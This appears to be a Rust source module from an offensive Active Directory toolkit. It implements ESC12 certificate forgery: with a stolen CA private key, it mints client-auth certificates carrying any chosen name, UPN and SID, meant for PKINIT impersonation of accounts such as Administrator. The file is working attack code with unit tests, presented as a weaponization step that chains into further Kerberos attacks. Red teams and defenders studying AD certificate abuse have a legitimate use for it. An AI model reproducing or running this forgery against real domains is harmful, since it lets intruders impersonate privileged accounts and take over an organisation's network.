//! **WS-ESC12-FORGE.** Certificate forgery with a stolen CA key — the ESC12 weaponization step.
//!
//! ESC12 is a *shell-on-CA* class: once an operator holds the CA host (e.g. recovering a
//! YubiHSM auth key, or lifting a software-KSP CA `.pfx`), they can make the CA sign a
//! certificate for an arbitrary principal. This module is the equivalent of `certipy forge`:
//! given the CA certificate (for its Subject, which becomes the forged cert's Issuer) and the CA
//! **private key**, it mints a brand-new leaf certificate for any `subject` / UPN / SID and signs
//! it with the CA key. The forged cert + its fresh private key then PKINIT as the impersonated
//! principal (chains into `attack unpac` / `attack ptt`), with no enrollment, no template, and no
//! CA-side request at all — the signature is produced locally.
//!
//! The leaf is hand-rolled DER (reusing the tested encoders in [`crate::csr`]); only the Issuer
//! `Name` and the `Validity` window are lifted verbatim from the CA certificate via `picky` so the
//! forged chain validates against the real issuer and sits inside the CA's own validity period.

use crate::csr::{bit_string, build_sid_ext_value, ctx, int_bytes, null, oid, seq, set, tlv, utf8};
use anyhow::{anyhow, Context, Result};
use base64::Engine as _;
use rand::RngCore;
use rsa::pkcs1::DecodeRsaPrivateKey;
use rsa::pkcs8::{DecodePrivateKey, EncodePrivateKey};
use rsa::traits::PublicKeyParts;
use rsa::{Pkcs1v15Sign, RsaPrivateKey};
use sha2::{Digest, Sha256};

/// A forged certificate: DER bytes of the leaf cert + the PEM private key that matches it.
#[non_exhaustive]
pub struct ForgedCert {
    pub cert_der: Vec<u8>,
    pub key_pem: String,
}

/// What identity to forge into the leaf certificate.
pub struct ForgeParams<'a> {
    /// Subject CN of the forged cert, e.g. `Administrator`.
    pub subject_cn: &'a str,
    /// Optional UPN placed in the SAN `otherName` (what the KDC maps at PKINIT), e.g.
    /// `Administrator@corp.local`.
    pub upn: Option<&'a str>,
    /// Optional target objectSid for the `szOID_NTDS_CA_SECURITY_EXT` strong-mapping extension
    /// (KB5014754) — required to PKINIT cleanly against Full-Enforcement KDCs.
    pub sid: Option<&'a str>,
}

/// Forge a client-auth certificate signed by the supplied CA.
///
/// `ca_cert` is the CA's certificate (DER, or PEM with a `-----BEGIN CERTIFICATE-----` wrapper) —
/// its Subject becomes the forged cert's Issuer and its Validity is copied. `ca_key_pem` is the
/// CA's RSA private key (PKCS#8 or PKCS#1 PEM). The returned leaf is signed so it chains to the CA.
pub fn forge_cert(ca_cert: &[u8], ca_key_pem: &str, p: &ForgeParams) -> Result<ForgedCert> {
    use picky_asn1_x509::Certificate;

    let ca_der = normalize_cert_to_der(ca_cert)?;
    let ca: Certificate =
        picky_asn1_der::from_bytes(&ca_der).map_err(|e| anyhow!("parse CA certificate: {e}"))?;
    // The forged cert's Issuer is the CA cert's Subject; copy its Validity so the leaf sits inside
    // the CA's own window (no clock math, and no "not yet valid" surprises).
    let issuer_der = picky_asn1_der::to_vec(&ca.tbs_certificate.subject)
        .map_err(|e| anyhow!("re-encode CA subject (→ issuer): {e}"))?;
    let validity_der = picky_asn1_der::to_vec(&ca.tbs_certificate.validity)
        .map_err(|e| anyhow!("re-encode CA validity: {e}"))?;

    let ca_key = load_rsa_key(ca_key_pem).context("load CA private key")?;
    forge_from_parts(&issuer_der, &validity_der, &ca_key, p)
}

/// Core assembler: build + sign the leaf from a prepared Issuer `Name` DER and `Validity` DER.
/// Split out from [`forge_cert`] so the X.509 construction is testable without a real CA cert.
fn forge_from_parts(
    issuer_der: &[u8],
    validity_der: &[u8],
    ca_key: &RsaPrivateKey,
    p: &ForgeParams,
) -> Result<ForgedCert> {
    // Fresh leaf key — the whole point is that the operator holds this private key.
    let mut rng = rand::thread_rng();
    let leaf = RsaPrivateKey::new(&mut rng, 2048)?;
    let pk = leaf.to_public_key();

    // SubjectPublicKeyInfo { rsaEncryption NULL, BIT STRING(RSAPublicKey{n,e}) }.
    let rsa_pub = seq(&[
        int_bytes(pk.n().to_bytes_be()),
        int_bytes(pk.e().to_bytes_be()),
    ]
    .concat());
    let alg_rsa = seq(&[oid(&[1, 2, 840, 113549, 1, 1, 1]), null()].concat());
    let spki = seq(&[alg_rsa, bit_string(&rsa_pub)].concat());

    // version [0] EXPLICIT INTEGER v3(2).
    let version = ctx(0, &int_bytes(vec![2]));

    // serialNumber — 16 random bytes (int_bytes keeps it a positive INTEGER).
    let mut serial = [0u8; 16];
    rng.fill_bytes(&mut serial);
    let serial = int_bytes(serial.to_vec());

    // sha256WithRSAEncryption, used for both the tbs `signature` field and the outer sigAlg.
    let sig_alg = seq(&[oid(&[1, 2, 840, 113549, 1, 1, 11]), null()].concat());

    // subject Name { CN = subject_cn }.
    let subject = seq(&set(&seq(
        &[oid(&[2, 5, 4, 3]), utf8(p.subject_cn)].concat()
    )));

    // --- extensions ---
    let mut exts: Vec<u8> = Vec::new();
    // KeyUsage (critical): digitalSignature + keyEncipherment → BIT STRING 0xA0, 5 unused bits.
    exts.extend(extension(&[2, 5, 29, 15], true, &tlv(0x03, &[0x05, 0xA0])));
    // ExtendedKeyUsage: Client Authentication + Smartcard Logon + PKINIT Client Auth — covers both
    // schannel client auth and PKINIT so the forged cert authenticates broadly.
    let eku = seq(&[
        oid(&[1, 3, 6, 1, 5, 5, 7, 3, 2]),       // id-kp-clientAuth
        oid(&[1, 3, 6, 1, 4, 1, 311, 20, 2, 2]), // szOID_KP_SMARTCARD_LOGON
        oid(&[1, 3, 6, 1, 5, 5, 2, 3, 4]),       // id-pkinit-KPClientAuth
    ]
    .concat());
    exts.extend(extension(&[2, 5, 29, 37], false, &eku));
    // SAN otherName UPN (2.5.29.17) — what a weak/UPN-mapping KDC reads at PKINIT.
    if let Some(u) = p.upn {
        let other = ctx(
            0,
            &[oid(&[1, 3, 6, 1, 4, 1, 311, 20, 2, 3]), ctx(0, &utf8(u))].concat(),
        );
        let san = seq(&other);
        exts.extend(extension(&[2, 5, 29, 17], false, &san));
    }
    // szOID_NTDS_CA_SECURITY_EXT (1.3.6.1.4.1.311.25.2) — KB5014754 strong SID mapping.
    if let Some(sid) = p.sid {
        exts.extend(extension(
            &[1, 3, 6, 1, 4, 1, 311, 25, 2],
            false,
            &build_sid_ext_value(sid),
        ));
    }
    let extensions = ctx(3, &seq(&exts)); // [3] EXPLICIT Extensions

    // TBSCertificate.
    let tbs = seq(&[
        version,
        serial,
        sig_alg.clone(),
        issuer_der.to_vec(),
        validity_der.to_vec(),
        subject,
        spki,
        extensions,
    ]
    .concat());

    // Sign DER(tbs) with the CA key: signatureValue = RSA-PKCS#1v1.5(SHA-256(tbs)).
    let sig = ca_key.sign(Pkcs1v15Sign::new::<Sha256>(), &Sha256::digest(&tbs))?;
    let cert_der = seq(&[tbs, sig_alg, bit_string(&sig)].concat());

    let key_pem = leaf.to_pkcs8_pem(rsa::pkcs8::LineEnding::LF)?.to_string();
    Ok(ForgedCert { cert_der, key_pem })
}

/// One X.509 `Extension ::= SEQUENCE { extnID OID, critical BOOLEAN DEFAULT FALSE, extnValue OCTET STRING }`.
fn extension(extn_id: &[u32], critical: bool, value_der: &[u8]) -> Vec<u8> {
    let mut body = oid(extn_id);
    if critical {
        body.extend_from_slice(&[0x01, 0x01, 0xFF]); // BOOLEAN TRUE
    }
    body.extend(tlv(0x04, value_der)); // extnValue OCTET STRING wraps the extension's DER value
    seq(&body)
}

/// Accept a CA cert as raw DER or as a PEM `CERTIFICATE` block; return DER.
fn normalize_cert_to_der(bytes: &[u8]) -> Result<Vec<u8>> {
    if let Ok(s) = std::str::from_utf8(bytes) {
        if s.contains("-----BEGIN CERTIFICATE-----") {
            let b64: String = s
                .lines()
                .filter(|l| !l.starts_with("-----"))
                .collect::<Vec<_>>()
                .join("");
            return base64::engine::general_purpose::STANDARD
                .decode(b64.trim())
                .map_err(|e| anyhow!("decode PEM certificate: {e}"));
        }
    }
    Ok(bytes.to_vec())
}

/// Load an RSA private key from PKCS#8 or PKCS#1 PEM.
fn load_rsa_key(pem: &str) -> Result<RsaPrivateKey> {
    RsaPrivateKey::from_pkcs8_pem(pem)
        .or_else(|_| RsaPrivateKey::from_pkcs1_pem(pem))
        .map_err(|e| anyhow!("not a PKCS#8 or PKCS#1 RSA private key: {e}"))
}

#[cfg(test)]
mod tests {
    use super::*;

    /// Build a self-issued "CA" cert to forge against: issuer == subject == CN, standard exts only
    /// (so `picky` parses it cleanly), fixed UTCTime validity.
    fn make_ca(ca_key: &RsaPrivateKey, cn: &str) -> Vec<u8> {
        let issuer = seq(&set(&seq(&[oid(&[2, 5, 4, 3]), utf8(cn)].concat())));
        // Validity { notBefore UTCTime 2024-01-01, notAfter UTCTime 2034-01-01 }.
        let validity = seq(&[tlv(0x17, b"240101000000Z"), tlv(0x17, b"340101000000Z")].concat());
        let p = ForgeParams {
            subject_cn: cn,
            upn: None,
            sid: None,
        };
        forge_from_parts(&issuer, &validity, ca_key, &p)
            .unwrap()
            .cert_der
    }

    /// Minimal DER TLV reader → (tag, content slice, next offset).
    fn read_tlv(b: &[u8], pos: usize) -> (u8, &[u8], usize) {
        let tag = b[pos];
        let first = b[pos + 1];
        let (len, hdr) = if first < 0x80 {
            (first as usize, 2usize)
        } else {
            let n = (first & 0x7f) as usize;
            let mut l = 0usize;
            for i in 0..n {
                l = (l << 8) | b[pos + 2 + i] as usize;
            }
            (l, 2 + n)
        };
        let start = pos + hdr;
        (tag, &b[start..start + len], start + len)
    }

    /// Split a Certificate into (tbs DER, signature bytes) for signature verification.
    fn split_cert(der: &[u8]) -> (Vec<u8>, Vec<u8>) {
        let (_, body, _) = read_tlv(der, 0); // outer SEQUENCE content
                                             // tbs is the first element; capture its full TLV (tag..end).
        let (_, _tbs_content, after_tbs) = read_tlv(body, 0);
        let tbs = body[0..after_tbs].to_vec();
        let (_, _sigalg, after_alg) = read_tlv(body, after_tbs);
        let (_tag, sig_bits, _) = read_tlv(body, after_alg); // BIT STRING
        (tbs, sig_bits[1..].to_vec()) // drop the leading unused-bits byte
    }

    #[test]
    fn forged_cert_is_signed_by_the_ca_and_carries_identity() {
        let mut rng = rand::thread_rng();
        let ca_key = RsaPrivateKey::new(&mut rng, 2048).unwrap();
        let ca_cert = make_ca(&ca_key, "corp-CA");
        let ca_key_pem = ca_key
            .to_pkcs8_pem(rsa::pkcs8::LineEnding::LF)
            .unwrap()
            .to_string();

        let p = ForgeParams {
            subject_cn: "Administrator",
            upn: Some("Administrator@corp.local"),
            sid: Some("S-1-5-21-1-2-3-500"),
        };
        let forged = forge_cert(ca_cert.as_slice(), &ca_key_pem, &p).unwrap();

        // Structurally a cert.
        assert_eq!(forged.cert_der[0], 0x30);
        assert!(forged.key_pem.contains("BEGIN PRIVATE KEY"));

        // Signature chains to the CA: verify signatureValue over tbs with the CA public key.
        let (tbs, sig) = split_cert(&forged.cert_der);
        ca_key
            .to_public_key()
            .verify(Pkcs1v15Sign::new::<Sha256>(), &Sha256::digest(&tbs), &sig)
            .expect("forged signature must verify against the CA public key");

        // Issuer copied from the CA subject ("corp-CA") appears verbatim.
        assert!(
            forged.cert_der.windows(7).any(|w| w == b"corp-CA"),
            "issuer CN (CA subject) must be embedded"
        );
        // UPN SAN OID (1.3.6.1.4.1.311.20.2.3) and SID-ext OID (1.3.6.1.4.1.311.25.2) present.
        let upn_oid: &[u8] = &[
            0x06, 0x0a, 0x2b, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x14, 0x02, 0x03,
        ];
        let sid_oid: &[u8] = &[
            0x06, 0x09, 0x2b, 0x06, 0x01, 0x04, 0x01, 0x82, 0x37, 0x19, 0x02,
        ];
        assert!(
            forged.cert_der.windows(upn_oid.len()).any(|w| w == upn_oid),
            "UPN SAN missing"
        );
        assert!(
            forged.cert_der.windows(sid_oid.len()).any(|w| w == sid_oid),
            "SID extension missing"
        );
        // The impersonated UPN and SID strings ride in the cert.
        assert!(forged
            .cert_der
            .windows(24)
            .any(|w| w == b"Administrator@corp.local"));
        assert!(forged
            .cert_der
            .windows(18)
            .any(|w| w == b"S-1-5-21-1-2-3-500"));
    }

    #[test]
    fn rejects_garbage_ca_cert() {
        let mut rng = rand::thread_rng();
        let ca_key = RsaPrivateKey::new(&mut rng, 2048).unwrap();
        let ca_key_pem = ca_key
            .to_pkcs8_pem(rsa::pkcs8::LineEnding::LF)
            .unwrap()
            .to_string();
        let p = ForgeParams {
            subject_cn: "x",
            upn: None,
            sid: None,
        };
        assert!(forge_cert(b"not a certificate", &ca_key_pem, &p).is_err());
    }
}
